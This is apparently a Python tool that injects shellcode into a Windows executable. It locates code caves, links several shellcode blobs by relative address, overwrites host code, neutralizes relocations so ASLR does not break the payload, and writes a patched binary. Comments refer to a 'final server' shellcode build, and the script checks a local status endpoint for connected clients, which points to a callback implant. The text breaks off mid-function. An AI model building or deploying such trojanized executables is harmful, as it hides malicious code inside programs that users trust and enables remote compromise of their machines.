#!/usr/bin/env python3
from ast import If
from ctypes.wintypes import BOOL
from logging import config
from math import inf

# from pickle import TRUE
import subprocess
import sys
from tkinter import messagebox
from typing import Dict, Tuple, List, Any
import pefile
import json
import struct
import os
import requests
import psutil
import itertools  # 用于更高效地查找代码空间组合
import ctypes
import tkinter as tk
from tkinter import filedialog, simpledialog, scrolledtext


class Config:
    """
    将所有配置项集中管理，方便修改。
    """

    _SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

    try:
        _CONFIG_PATH = os.path.join(_SCRIPT_DIR, "config.json")
        with open(_CONFIG_PATH, "r", encoding="utf-8") as f:
            _config_data = json.load(f)

        进程名 = _config_data["进程名"]
        BasePath = _config_data["BasePath"]
    except (FileNotFoundError, KeyError) as e:
        print(f"[!] 配置文件 'config.json' 加载失败: {e}")
        print(
            "[!] 请确保 'config.json' 文件存在于脚本同级目录，并包含 '进程名' 和 'BasePath' 键。"
        )
        exit(1)  # 关键配置缺失，直接退出

    输出后缀 = "_output.exe"
    TARGET_PE = BasePath + 进程名
    OUTPUT_PE = TARGET_PE + 输出后缀
    CAVES_JSON_SUFFIX = ".json"
    USED_CAVES_JSON = BasePath + "used_caves.json"

    _PROJECT_ROOT = os.path.dirname(_SCRIPT_DIR)
    FINAL_SHELLCODE_DIR = os.path.join(_PROJECT_ROOT, "上海冲锋_最终服务器")
    _BATCH_CONFIG_PATH = os.path.join(_SCRIPT_DIR, "batch_config.json")
    try:
        with open(_BATCH_CONFIG_PATH, "r", encoding="utf-8") as f:
            _batch_config = json.load(f)
        if not isinstance(_batch_config, list) or not _batch_config:
            raise ValueError("batch_config.json 必须是非空数组")
        _output_name = str(_batch_config[0]["output_name"]).strip()
        if not _output_name:
            raise ValueError("batch_config.json 第一项 output_name 为空")
        if not _output_name.lower().endswith(".exe"):
            _output_name += ".exe"
    except (OSError, ValueError, KeyError, TypeError) as e:
        print(f"[!] batch_config.json 加载失败: {e}")
        exit(1)

    FINAL_OUTPUT_PE = os.path.join(BasePath, _output_name)
    # 服务器 IP/端口已改为 payload 编译期常量：
    # 本地测试使用 上海冲锋\Common.h 的 127.0.0.1:7878；
    # 最终产物使用 上海冲锋_最终服务器\ 的最终服务器 shellcode。
    # 用于存储 find_suitable_code_caves 返回的 RVA 地址
    Current_found_rvas = {}  # 实例化为字典，用于存储实际找到的RVA地址
    # =========================================================================
    # === 自动链接的核心：将所有Shellcode配置放入一个列表中 ===
    # =========================================================================

    SHELLCODES = [
        {
            "id": "main",  # 唯一标识符，用于内部处理
            "name": "ShellCodeOEP",
            "bin_file": os.path.join(_SCRIPT_DIR, "ShellCodeOEP.bin"),
            "json_file": os.path.join(_SCRIPT_DIR, "ShellCodeOEP.json"),
            "rva": 0,  # 显式初始化为整数，避免类型冲突
        },
        {
            "id": "InitEnv",
            "name": "InitEnv",
            "bin_file": os.path.join(_SCRIPT_DIR, "InitEnv.bin"),
            "json_file": os.path.join(_SCRIPT_DIR, "InitEnv.json"),
            "rva": 0,
        },
        {
            "id": "FindHash",
            "name": "FindHash",
            "bin_file": os.path.join(_SCRIPT_DIR, "FindHash.bin"),
            "json_file": os.path.join(_SCRIPT_DIR, "FindHash.json"),
            "rva": 0,
        },
        # {
        #     "id": "adda",
        #     "name": "adda",
        #     "bin_file": os.path.join(_SCRIPT_DIR, "adda.bin"),
        #     "json_file": os.path.join(_SCRIPT_DIR, "adda.json"),
        #     "rva": 0,
        # },
    ]

    FINAL_SHELLCODES = [
        {
            "id": "main",
            "name": "ShellCodeOEP",
            "bin_file": os.path.join(FINAL_SHELLCODE_DIR, "ShellCodeOEP.bin"),
            "json_file": os.path.join(FINAL_SHELLCODE_DIR, "ShellCodeOEP.json"),
            "rva": 0,
        },
        {
            "id": "InitEnv",
            "name": "InitEnv",
            "bin_file": os.path.join(FINAL_SHELLCODE_DIR, "InitEnv.bin"),
            "json_file": os.path.join(FINAL_SHELLCODE_DIR, "InitEnv.json"),
            "rva": 0,
        },
        {
            "id": "FindHash",
            "name": "FindHash",
            "bin_file": os.path.join(FINAL_SHELLCODE_DIR, "FindHash.bin"),
            "json_file": os.path.join(FINAL_SHELLCODE_DIR, "FindHash.json"),
            "rva": 0,
        },
    ]

    # 选择 cave 时必须同时容纳本地测试 shellcode 和最终服务器 shellcode。
    for _local_sc, _final_sc in zip(SHELLCODES, FINAL_SHELLCODES):
        _required_size = os.path.getsize(_local_sc["bin_file"])
        if os.path.isfile(_final_sc["bin_file"]):
            _required_size = max(_required_size, os.path.getsize(_final_sc["bin_file"]))
        _local_sc["required_size"] = _required_size
    # =========================================================================


def find_suitable_code_cavesold(
    pe: pefile.PE, shellcode_configs: List[dict]
) -> Dict[str, int] | None:
    """
    从JSON文件中为所有给定的shellcode查找独立的、足够大的代码空间。

    核心逻辑:
    - 为 'main' shellcode 从地址最低的可用空间开始搜索 (从前往后)。
    - 为其他 shellcode 从地址最高的可用空间开始搜索 (从后往前)。
    - 使用 itertools.product 高效地查找无冲突的地址组合。
    - 自动跳过之前已使用过的地址。
    """
    caves_json_file = Config.TARGET_PE + Config.CAVES_JSON_SUFFIX
    print(
        f"\n[*] 正在使用 '{caves_json_file}' 为 {len(shellcode_configs)} 个shellcode寻找合适的代码空间..."
    )

    try:
        # 1. 获取所有shellcode的实际大小（取本地测试与最终版本中的较大值）
        for sc in shellcode_configs:
            sc["size"] = int(sc.get("required_size", os.path.getsize(sc["bin_file"])))
            print(f"    - '{sc['name']}' 需要大小: {sc['size']} 字节。")

        # 2. 读取并解析可用的代码空间列表
        try:
            with open(caves_json_file, "r") as f:
                available_caves = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            print(
                f"    - [!] 警告: '{caves_json_file}' 不存在或为空，将创建并视为空列表。"
            )
            available_caves = []
            with open(caves_json_file, "w") as f:
                json.dump(available_caves, f)
        for cave in available_caves:
            cave["start_address"] = int(str(cave["start_address"]), 16)

        # 3. 读取已使用的地址列表，避免重复使用
        used_addresses = set()
        try:
            with open(Config.USED_CAVES_JSON, "r") as f:
                used_addresses = set(json.load(f))
            print(f"    - 发现 {len(used_addresses)} 个已使用地址，将予以排除。")
        except (FileNotFoundError, json.JSONDecodeError):
            print("    - 未发现已使用地址记录，全新开始。")

    except FileNotFoundError as e:
        print(f"    - [!] 错误: 找不到必要文件: {e.filename}。")
        return None
    except Exception as e:
        print(f"    - [!] 错误: 处理输入文件时出错: {e}")
        return None

    # 4. 筛选出所有符合基本条件的候选空间（排除OEP和已用地址）
    if pe.OPTIONAL_HEADER is None:
        print("[!] 错误: PE文件的OPTIONAL_HEADER为None，文件可能损坏或格式不支持。")
        return None
    oep_rva = pe.OPTIONAL_HEADER.AddressOfEntryPoint
    print(f"    - 排除原始入口点: 0x{oep_rva:X}")

    base_candidates = [
        c
        for c in available_caves
        if c["start_address"] != oep_rva and c["start_address"] not in used_addresses
    ]

    # 5. 为每个shellcode生成其候选空间列表，并根据ID应用不同的排序策略
    candidate_lists = []
    # 为了让itertools更快地找到解，可以先处理需求空间较大的shellcode，但当前按size升序也可以工作
    sorted_shellcode_configs = sorted(shellcode_configs, key=lambda x: x["size"])

    for sc in sorted_shellcode_configs:
        # 根据 shellcode ID 决定搜索方向
        if sc["id"] == "main":
            # 对于 'main'，优先使用地址靠前的空间
            # 排序键: (空间大小 升序, 起始地址 升序)
            sort_key = lambda cave: (cave["size"], cave["start_address"])
            print(f"    - 为 '{sc['name']}' (main) 配置搜索策略: 从前往后。")
        else:
            # 对于其他 shellcode，优先使用地址靠后的空间
            # 排序键: (空间大小 升序, 起始地址 降序)
            # 通过对地址取负数来实现降序排列
            sort_key = lambda cave: (cave["size"], -cave["start_address"])
            print(f"    - 为 '{sc['name']}' 配置搜索策略: 从后往前。")

        # 过滤出足够大的空间并排序
        sc_candidates = sorted(
            [c for c in base_candidates if c["size"] >= sc["size"]], key=sort_key
        )

        if not sc_candidates:
            print(f"    - [!] 错误: 找不到适用于 '{sc['name']}' 的代码空间。")
            return None
        candidate_lists.append(sc_candidates)

    # 6. 使用 itertools.product 查找第一个不冲突的组合
    # product 会生成所有候选列表的笛卡尔积，例如 ([c1,c2], [d1,d2]) -> (c1,d1), (c1,d2), (c2,d1), (c2,d2)
    print("[*] 正在计算无冲突的地址组合...")
    for combination in itertools.product(*candidate_lists):
        # 提取组合中所有cave的地址
        addresses = [cave["start_address"] for cave in combination]

        # 检查地址是否有重复，确保每个shellcode注入到独立空间
        if len(addresses) == len(set(addresses)):
            # 找到了一个有效的组合
            found_rvas = {}
            print(f"[+] 成功找到一组可用的注入位置:")
            for i, sc in enumerate(sorted_shellcode_configs):
                cave = combination[i]
                rva = cave["start_address"]
                found_rvas[sc["id"]] = rva
                print(
                    f"    - '{sc['name']}' 将被注入到 RVA 0x{rva:X} (空间大小: {cave['size']})"
                )

            return found_rvas

    print("    - [!] 错误: 无法为所有shellcode找到一组互不冲突的注入位置。")

    return None


def find_suitable_code_caves(
    pe: pefile.PE, shellcode_configs: List[dict]
) -> Dict[str, int] | None:
    """
    从JSON文件中为所有给定的shellcode查找独立的、足够大的代码空间。

    修正后的策略:
    1. 优先处理 'main' shellcode，确保其获得尽可能低的地址。
    2. 迭代 'main' 的每一个可能性（从低地址到高地址）。
    3. 在每个可能性下，尝试为所有其他 shellcode 在剩余空间中寻找一个有效的组合（从高地址到低地址）。
    4. 返回找到的第一个完整、有效的组合。
    """
    caves_json_file = Config.TARGET_PE + Config.CAVES_JSON_SUFFIX
    print(
        f"\n[*] 使用 '{caves_json_file}' 为 {len(shellcode_configs)} 个shellcode寻找合适的代码空间 (新策略)..."
    )

    try:
        # 1. 预处理：加载所有必要信息
        for sc in shellcode_configs:
            sc["size"] = os.path.getsize(sc["bin_file"])
        with open(caves_json_file, "r") as f:
            available_caves = [
                {"start_address": int(str(c["start_address"]), 16), "size": c["size"]}
                for c in json.load(f)
            ]
        used_addresses = set()
        try:
            with open(Config.USED_CAVES_JSON, "r") as f:
                used_addresses = set(json.load(f))
        except (FileNotFoundError, json.JSONDecodeError):
            pass  # 文件不存在或为空是正常情况

        if pe.OPTIONAL_HEADER is None:
            print("[!] 错误: PE文件的OPTIONAL_HEADER为None，文件可能损坏或格式不支持。")
            return None
        oep_rva = pe.OPTIONAL_HEADER.AddressOfEntryPoint
        base_candidates = [
            c
            for c in available_caves
            if c["start_address"] != oep_rva
            and c["start_address"] not in used_addresses
        ]
        print(
            f"    - 共找到 {len(base_candidates)} 个初始候选空间 (已排除OEP和已用地址)。"
        )

    except FileNotFoundError as e:
        print(f"    - [!] 错误: 找不到必要文件: {e.filename}。")
        return None
    except Exception as e:
        print(f"    - [!] 错误: 预处理文件时出错: {e}")
        return None

    # 2. 分离 'main' 和其他 shellcode
    main_config = next((sc for sc in shellcode_configs if sc["id"] == "main"), None)
    other_configs = [sc for sc in shellcode_configs if sc["id"] != "main"]

    if not main_config:
        print("    - [!] 错误: 在配置中找不到 id 为 'main' 的 shellcode。")
        return None

    # 3. 为 'main' 生成并排序候选列表 (最优先)
    main_candidates = sorted(
        [c for c in base_candidates if c["size"] >= main_config["size"]],
        key=lambda c: c["start_address"],  # 关键：只按地址升序排列
    )
    if not main_candidates:
        print(f"    - [!] 错误: 找不到适用于 '{main_config['name']}' 的代码空间。")
        return None
    print(
        f"[*] 已为 'main' 找到 {len(main_candidates)} 个候选空间，将从最低地址开始尝试。"
    )

    # 4. 迭代 'main' 的每个可能性，并尝试求解剩余部分
    for i, main_cave in enumerate(main_candidates):
        main_rva = main_cave["start_address"]
        print(
            f"\n[->] 尝试第 {i+1} 个 'main' 候选位置: RVA 0x{main_rva:X} (大小: {main_cave['size']})"
        )

        # a. 准备用于其他 shellcode 的剩余空间
        remaining_caves = [c for c in base_candidates if c["start_address"] != main_rva]

        # b. 为其他 shellcode 生成候选列表
        other_candidate_lists = []
        possible = True
        for sc in other_configs:
            # 排序键: (空间大小 升序, 起始地址 降序)
            sort_key = lambda c: (c["size"], -c["start_address"])

            sc_candidates = sorted(
                [c for c in remaining_caves if c["size"] >= sc["size"]], key=sort_key
            )

            if not sc_candidates:
                print(
                    f"    - [!] 在此假设下，无法为 '{sc['name']}' 找到可用空间。尝试下一个 'main' 位置。"
                )
                possible = False
                break
            other_candidate_lists.append(sc_candidates)

        if not possible:
            continue

        # c. 使用 itertools.product 查找其他 shellcode 的组合
        print(
            f"    - 正在为其余 {len(other_configs)} 个 shellcode 在 {len(remaining_caves)} 个剩余空间中寻找组合..."
        )
        for combination in itertools.product(*other_candidate_lists):
            addresses = [cave["start_address"] for cave in combination]
            if len(addresses) == len(set(addresses)):
                # 找到了一个有效的组合！
                print("[+] 成功！找到一个完整的解决方案:")

                found_rvas = {main_config["id"]: main_rva}
                print(
                    f"    - '{main_config['name']}' (main) 将被注入到 RVA 0x{main_rva:X}"
                )

                for j, sc in enumerate(other_configs):
                    cave = combination[j]
                    rva = cave["start_address"]
                    found_rvas[sc["id"]] = rva
                    print(
                        f"    - '{sc['name']}' 将被注入到 RVA 0x{rva:X} (空间大小: {cave['size']})"
                    )

                return found_rvas  # 返回第一个找到的完整解

        print("    - 未能为其他 shellcode 找到不冲突的组合。")

    print(
        "\n[!] 严重错误: 遍历了所有 'main' 的可能性，但仍无法找到一个能安置所有 shellcode 的方案。"
    )
    return None


def process_and_patch_shellcode(
    shellcode_config: dict,
) -> Tuple[bytes, dict]:
    """
    加载位置无关 shellcode。
    新格式要求 relocations(DIR32 绝对地址重定位)为空；跨模块调用只通过
    rel32_imports 在 PASS 2 按 RVA 差值回填，因此完全不依赖 ImageBase。
    """
    bin_file = shellcode_config["bin_file"]
    json_file = shellcode_config["json_file"]

    print(f"\n[*] Processing shellcode from '{bin_file}'...")

    try:
        with open(bin_file, "rb") as f:
            shellcode_bytes = f.read()
        with open(json_file, "r", encoding="utf-8") as f:
            shellcode_info = json.load(f)
    except FileNotFoundError as e:
        print(f"    - [!] Error: Cannot find file {e.filename}. Aborting.")
        raise

    if shellcode_info.get("relocations"):
        raise RuntimeError(
            "shellcode '%s' 仍包含 DIR32 绝对重定位 %s；请检查源码是否又引入全局变量/字符串常量"
            % (shellcode_config["name"], shellcode_info["relocations"])
        )

    print("    - No DIR32 relocations (position independent).")
    return bytes(shellcode_bytes), shellcode_info


def inject_bytes_at_rva(pe: pefile.PE, rva: int, data: bytes):
    """
    在指定的RVA处注入字节。
    """
    try:
        offset = pe.get_offset_from_rva(rva)
        print(
            f"[*] Injecting {len(data)} bytes at RVA 0x{rva:X} (File Offset: 0x{offset:X})"
        )
        pe.set_bytes_at_offset(offset, data)
    except pefile.PEFormatError:
        print(f"[!] Error: Cannot map RVA 0x{rva:X} to a file offset.")
        raise


def 清理覆盖区的基址重定位(pe: pefile.PE, overwritten_ranges):
    """
    覆盖宿主代码前，原 PE 的 .reloc 仍可能指向被覆盖字节。
    开启 ASLR 时，Windows 加载器会按这些重定位项给对应 4 字节加上
    实际基址与首选基址的差值，从而改坏已注入的 shellcode。

    这里把与覆盖区间相交的重定位项类型改为 ABSOLUTE(0)，保留块结构。
    修改 pefile 解析出的 RelocationData.type，确保 pe.write() 写回时
    不会被原始结构数据覆盖。
    overwritten_ranges: [(rva, length), ...]
    """
    if not overwritten_ranges:
        return []

    blocks = getattr(pe, "DIRECTORY_ENTRY_BASERELOC", None)
    if not blocks:
        return []

    neutralized = []
    for block in blocks:
        for entry in getattr(block, "entries", []):
            reloc_type = getattr(entry, "type", 0)
            if not reloc_type:
                continue

            reloc_rva = entry.rva
            # HIGHLOW=4字节，DIR64=8字节，其余旧类型按2字节处理。
            field_size = {1: 2, 2: 2, 3: 4, 4: 2, 10: 8}.get(
                reloc_type, 4
            )
            overlaps = any(
                reloc_rva < start + length
                and reloc_rva + field_size > start
                for start, length in overwritten_ranges
            )
            if overlaps:
                entry.type = 0
                neutralized.append((reloc_rva, reloc_type))

    return neutralized


def 关闭重定位(pe: pefile.PE, 检测是否退出: bool):
    # --- 您可以将其添加到 main 函数的开头 ---
    # 1. 检查并设置 ImageBase
    # 对于32位EXE，首选的基地址通常是 0x400000
    # preferred_image_base = 0x400000
    # if pe.OPTIONAL_HEADER.ImageBase != preferred_image_base:
    #     print(f"    - Current ImageBase is 0x{pe.OPTIONAL_HEADER.ImageBase:X}. Setting it to the preferred 0x{preferred_image_base:X}.")
    #     pe.OPTIONAL_HEADER.ImageBase = preferred_image_base
    # else:
    #     print(f"    - ImageBase is already set to the preferred 0x{preferred_image_base:X}.")

    # 2. 检查并禁用 ASLR (地址空间布局随机化)
    # DYNAMIC_BASE 标志表示该文件是地址无关的，可以被重定位
    dynamic_base_flag = pefile.DLL_CHARACTERISTICS[
        "IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE"
    ]
    if pe.OPTIONAL_HEADER.DllCharacteristics & dynamic_base_flag:
        if 检测是否退出:
            exit()
        print("    - ASLR (DYNAMIC_BASE flag) is currently ENABLED.")
        # 使用按位与非操作来移除该标志，从而禁用 ASLR
        pe.OPTIONAL_HEADER.DllCharacteristics &= ~dynamic_base_flag
        print("    - ASLR (DYNAMIC_BASE flag) has been DISABLED.")
    else:
        print("    - ASLR (DYNAMIC_BASE flag) is already DISABLED.")

    # 3. 检查重定位表是否已被剥离
    # 如果 RELOCS_STRIPPED 标志存在, 说明文件已不包含重定位信息，无法重定位
    relocs_stripped_flag = pefile.IMAGE_CHARACTERISTICS["IMAGE_FILE_RELOCS_STRIPPED"]
    if pe.FILE_HEADER.Characteristics & relocs_stripped_flag:
        print(
            "    - Relocation info is already stripped (IMAGE_FILE_RELOCS_STRIPPED flag is set)."
        )
    else:
        print(
            "    - Relocation info is present (IMAGE_FILE_RELOCS_STRIPPED flag is not set)."
        )


def 处理pe() -> bool:
    """
    主执行函数
    """
    try:
        print(f"[*] Loading target PE: {Config.TARGET_PE}")
        pe = pefile.PE(Config.TARGET_PE)
        # shellcode 全部使用 RVA/REL32 相对寻址，不再依赖 DYNAMIC_BASE 状态。

        all_shellcodes = Config.SHELLCODES

        # --- 步骤 1: 动态查找所有注入点 ---
        found_rvas = find_suitable_code_cavesold(pe, all_shellcodes)
        if not found_rvas:
            print(
                "\n[!] Critical: Failed to find suitable injection locations. Aborting."
            )
            return False

        Config.Current_found_rvas = found_rvas

        # 将找到的RVA更新到各自的配置中
        for sc_config in all_shellcodes:
            sc_config["rva"] = int(found_rvas[sc_config["id"]])

        # --- 步骤 2: 第一阶段 - 处理所有Shellcode并建立导出表 ---
        processed_data = {}
        export_address_map = {}
        print(
            "\n"
            + "=" * 20
            + " PASS 1: Processing Shellcodes and Collecting Exports "
            + "=" * 20
        )

        for sc_config in all_shellcodes:
            sc_id = sc_config["id"]
            blob_rva = sc_config["rva"]
            patched_bytes, info = process_and_patch_shellcode(sc_config)

            # 1. 将不可变的 bytes 转换为可变的 bytearray
            mutable_patched_bytes = bytearray(patched_bytes)

            # 存储处理后的数据
            processed_data[sc_id] = {
                "bytes": mutable_patched_bytes,  # 使用 bytearray 以便后续修改
                "info": info,
                "rva": blob_rva,
            }

            # 扫描并注册导出函数（JSON 中的名称已规范化，例如 export_InitEnv）
            if "exports" in info:
                for name, offset in info["exports"].items():
                    export_name = name
                    export_rva = blob_rva + offset
                    if export_name in export_address_map:
                        print(
                            f"    - [!] Warning: Duplicate export '{export_name}' found! Overwriting previous entry."
                        )
                    export_address_map[export_name] = export_rva
                    print(
                        f"[+] Registered export '{export_name}' from '{sc_config['name']}' at RVA 0x{export_rva:X}"
                    )

        print(f"\n[*] Export table constructed with {len(export_address_map)} entries.")

        # --- 步骤 3: 第二阶段 - 解析导入并链接 ---
        print("\n" + "=" * 20 + " PASS 2: Resolving Rel32 Imports and Linking " + "=" * 20)

        for sc_id, data in processed_data.items():
            sc_name = next(sc["name"] for sc in all_shellcodes if sc["id"] == sc_id)
            print(f"\n[*] Linking rel32 imports for '{sc_name}'...")
            rel32_imports = data["info"].get("rel32_imports", [])
            if not rel32_imports:
                print("    - No rel32 imports found to link.")
                continue

            source_rva = data["rva"]
            for item in rel32_imports:
                symbol = item["symbol"]
                offset = int(item["offset"])

                if symbol not in export_address_map:
                    print(
                        f"    - [!] Critical Error: Unresolved rel32 import '{symbol}' for shellcode '{sc_name}'. Aborting."
                    )
                    raise KeyError(f"Unresolved rel32 import: {symbol}")

                if offset < 0 or offset + 4 > len(data["bytes"]):
                    raise ValueError(
                        "invalid rel32 patch offset %d in '%s'" % (offset, sc_name)
                    )

                target_rva = export_address_map[symbol]
                site_rva = source_rva + offset
                # REL32 位移相对“下一条指令地址”（字段地址 + 4）计算；
                # 两端都基于 RVA，加载时统一加上的 ImageBase 在差值中抵消。
                disp = target_rva - (site_rva + 4)
                if not (-0x80000000 <= disp <= 0x7FFFFFFF):
                    raise ValueError(
                        "rel32 displacement out of range: %d" % disp
                    )

                data["bytes"][offset : offset + 4] = struct.pack("<i", disp)
                print(
                    f"    - Resolved '{symbol}': site RVA 0x{site_rva:X} -> target RVA 0x{target_rva:X}, disp 0x{disp & 0xFFFFFFFF:08X}"
                )

        # --- 步骤 4: 注入所有已链接的Shellcode ---
        print("\n" + "=" * 20 + " Final Pass: Injecting Patched Shellcodes " + "=" * 20)
        for sc_config in all_shellcodes:
            sc_id = sc_config["id"]
            final_bytes = bytes(processed_data[sc_id]["bytes"])
            inject_bytes_at_rva(pe, sc_config["rva"], final_bytes)

        # --- 步骤 4.5: 清理覆盖区间的基址重定位，避免 ASLR 加载时改坏 shellcode ---
        overwritten_ranges = [
            (sc_config["rva"], len(processed_data[sc_config["id"]]["bytes"]))
            for sc_config in all_shellcodes
        ]
        neutralized_relocs = 清理覆盖区的基址重定位(pe, overwritten_ranges)
        if neutralized_relocs:
            print(
                f"\n[*] Neutralized {len(neutralized_relocs)} base relocations "
                "in overwritten ranges:"
            )
            for reloc_rva, reloc_type in neutralized_relocs:
                print(
                    f"    - RVA 0x{reloc_rva:X} type={reloc_type} -> ABSOLUTE"
                )
        else:
            print("\n[*] No base relocations found in overwritten ranges.")

        # --- 步骤 5: 保存修改后的文件 ---
        print(f"\n[*] Writing final patched PE to: {Config.OUTPUT_PE}")
        pe.write(Config.OUTPUT_PE)
        print(f"\n[SUCCESS] PE file '{Config.OUTPUT_PE}' patched successfully.")

        # --- 步骤 6: 记录本次使用的全部地址 ---
        print(f"[*] Recording used addresses to '{Config.USED_CAVES_JSON}'...")
        try:
            with open(Config.USED_CAVES_JSON, "r") as f:
                used_list = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            used_list = []

        used_set = set(used_list)
        for rva in found_rvas.values():
            used_set.add(rva)

        with open(Config.USED_CAVES_JSON, "w") as f:
            json.dump(list(used_set), f, indent=4)
        print("    - Successfully updated used addresses record.")

    except KeyError as e:
        print(f"\n[!] An unexpected error occurred: {e}")
        print(
            "    - Please check if your shellcode JSON files contain all required 'exports' and that all 'rel32_imports' have a matching 'export'."
        )
        return False
    except Exception as e:
        print(f"\n[!] An unexpected error occurred: {e}")
        return False
    finally:
        if "pe" in locals() and pe:
            pe.close()

    return True


def 生成最终服务器产物(found_rvas: Dict[str, int]) -> str:
    """用最终服务器 shellcode 在同一组 cave RVA 上生成最终产物。"""
    print("\n" + "=" * 20 + " FINAL: Building final-server output " + "=" * 20)

    if os.path.abspath(Config.FINAL_OUTPUT_PE).lower() == os.path.abspath(
        Config.TARGET_PE
    ).lower():
        raise RuntimeError("最终输出路径与原始宿主相同")

    with open(Config.TARGET_PE + Config.CAVES_JSON_SUFFIX, "r", encoding="utf-8") as f:
        funcs = json.load(f)
    cave_sizes = {
        int(str(item["start_address"]), 16): int(item["size"]) for item in funcs
    }

    all_shellcodes = [dict(sc) for sc in Config.FINAL_SHELLCODES]
    for sc_config in all_shellcodes:
        sc_id = sc_config["id"]
        if sc_id not in found_rvas:
            raise RuntimeError(f"缺少 cave 记录: {sc_id}")
        rva = int(found_rvas[sc_id])
        sc_config["rva"] = rva
        size = os.path.getsize(sc_config["bin_file"])
        if rva not in cave_sizes or cave_sizes[rva] < size:
            raise RuntimeError(
                f"最终 shellcode '{sc_config['name']}' 需要 {size} 字节，"
                f"RVA 0x{rva:X} 的空间为 {cave_sizes.get(rva, 0)}"
            )

    pe = pefile.PE(Config.TARGET_PE)
    try:
        processed_data = {}
        export_address_map = {}

        print(
            "\n"
            + "=" * 20
            + " FINAL PASS 1: Processing Final Shellcodes and Collecting Exports "
            + "=" * 20
        )
        for sc_config in all_shellcodes:
            sc_id = sc_config["id"]
            blob_rva = sc_config["rva"]
            patched_bytes, info = process_and_patch_shellcode(sc_config)
            processed_data[sc_id] = {
                "bytes": bytearray(patched_bytes),
                "info": info,
                "rva": blob_rva,
            }

            if "exports" in info:
                for name, offset in info["exports"].items():
                    export_name = name
                    export_rva = blob_rva + offset
                    if export_name in export_address_map:
                        print(
                            f"    - [!] Warning: Duplicate final export '{export_name}'!"
                        )
                    export_address_map[export_name] = export_rva
                    print(
                        f"[+] Registered final export '{export_name}' at RVA 0x{export_rva:X}"
                    )

        print(f"\n[*] Final export table constructed with {len(export_address_map)} entries.")

        print("\n" + "=" * 20 + " FINAL PASS 2: Resolving Rel32 Imports " + "=" * 20)
        for sc_id, data in processed_data.items():
            sc_name = next(sc["name"] for sc in all_shellcodes if sc["id"] == sc_id)
            print(f"\n[*] Linking final rel32 imports for '{sc_name}'...")
            rel32_imports = data["info"].get("rel32_imports", [])
            if not rel32_imports:
                print("    - No rel32 imports found to link.")
                continue

            source_rva = data["rva"]
            for item in rel32_imports:
                symbol = item["symbol"]
                offset = int(item["offset"])
                if symbol not in export_address_map:
                    raise KeyError(
                        f"Unresolved final rel32 import '{symbol}' for '{sc_name}'"
                    )
                if offset < 0 or offset + 4 > len(data["bytes"]):
                    raise ValueError(
                        "invalid final rel32 patch offset %d in '%s'" % (offset, sc_name)
                    )

                target_rva = export_address_map[symbol]
                site_rva = source_rva + offset
                disp = target_rva - (site_rva + 4)
                if not (-0x80000000 <= disp <= 0x7FFFFFFF):
                    raise ValueError("rel32 displacement out of range: %d" % disp)

                data["bytes"][offset : offset + 4] = struct.pack("<i", disp)
                print(
                    f"    - Resolved final '{symbol}': site RVA 0x{site_rva:X} -> "
                    f"target RVA 0x{target_rva:X}, disp 0x{disp & 0xFFFFFFFF:08X}"
                )

        print("\n" + "=" * 20 + " FINAL PASS 3: Injecting Final Shellcodes " + "=" * 20)
        for sc_config in all_shellcodes:
            sc_id = sc_config["id"]
            final_bytes = bytes(processed_data[sc_id]["bytes"])
            inject_bytes_at_rva(pe, sc_config["rva"], final_bytes)

        overwritten_ranges = [
            (sc_config["rva"], len(processed_data[sc_config["id"]]["bytes"]))
            for sc_config in all_shellcodes
        ]
        neutralized_relocs = 清理覆盖区的基址重定位(pe, overwritten_ranges)
        if neutralized_relocs:
            print(
                f"\n[*] Neutralized {len(neutralized_relocs)} base relocations "
                "in final overwritten ranges."
            )
        else:
            print("\n[*] No base relocations in final overwritten ranges.")

        print(f"\n[*] Writing final-server PE to: {Config.FINAL_OUTPUT_PE}")
        pe.write(Config.FINAL_OUTPUT_PE)
    finally:
        pe.close()

    print(f"[SUCCESS] Final PE written: {Config.FINAL_OUTPUT_PE}")
    return Config.FINAL_OUTPUT_PE


# =========================================================================
# === 以下函数与核心逻辑无关，保持不变 ===
# =========================================================================


def 检测是否成功() -> bool:
    """
    检查服务端的 /status 接口，
    如果 server_running 为 true 且 connected_clients > 0，则返回 True。
    否则返回 False。
    """
    url = "http://127.0.0.1:8000/status"  # FastAPI 服务的地址
    try:
        response = requests.get(url, timeout=0.05)
        if response.status_code == 200:
            data = response.json()
            if (
                data.get("server_running") is True
                and data.get("connected_clients", 0) > 0
            ):
                return True
    except requests.exceptions.RequestException:
        # 在快速循环中，连接失败是正常的，可以不打印
        return False
    except Exception as e:
        print(f"发生未知错误: {e}")
        return False
    return False


def 进程是否存在() -> bool:
    """
    通过进程名检查并结束目标进程。
    """
    process_name = Config.进程名 + Config.输出后缀

    for proc in psutil.process_iter(["pid", "name"]):
        try:
            if proc.info["name"].lower() == process_name.lower():
                p = psutil.Process(proc.pid)
                return True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.TimeoutExpired) as e:
            print(f"进程管理：结束进程 {proc.pid} 时出错: {e}")
            return False

    print(f"进程管理：未找到名为 '{process_name}' 的正在运行的进程。")
    return False


def 检测并结束进程():
    """
    通过进程名检查并结束目标进程。
    """
    process_name = Config.进程名 + Config.输出后缀
    print(f"进程管理：正在查找并结束名为 '{process_name}' 的进程...")

    found_and_terminated = False
    for proc in psutil.process_iter(["pid", "name"]):
        try:
            if proc.info["name"].lower() == process_name.lower():
                print(f"进程管理：发现正在运行的进程 (PID: {proc.pid})，正在结束它...")
                p = psutil.Process(proc.pid)
                p.terminate()
                p.wait(timeout=3)
                print(f"进程管理：进程 {proc.pid} 已成功结束。")
                found_and_terminated = True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.TimeoutExpired) as e:
            print(f"进程管理：结束进程 {proc.pid} 时出错: {e}")

    if not found_and_terminated:
        print(f"进程管理：未找到名为 '{process_name}' 的正在运行的进程。")


import win32process
import win32con
import win32api


def 启动进程():
    subprocess.Popen(Config.OUTPUT_PE)


def 启动并暂停进程():
    """
    以暂停状态启动一个进程，并返回进程信息。
    """
    pe_path = Config.OUTPUT_PE
    # STARTUPINFO 结构用于指定新进程的主窗口特性
    startup_info = win32process.STARTUPINFO()

    # 调用 CreateProcess 函数
    # 关键参数是 dwCreationFlags，我们设置为 CREATE_SUSPENDED
    try:
        hProcess, hThread, dwProcessId, dwThreadId = win32process.CreateProcess(
            None,  # appName
            f'"{pe_path}"',  # commandLine, 为路径加上引号以处理空格
            None,  # processAttributes
            None,  # threadAttributes
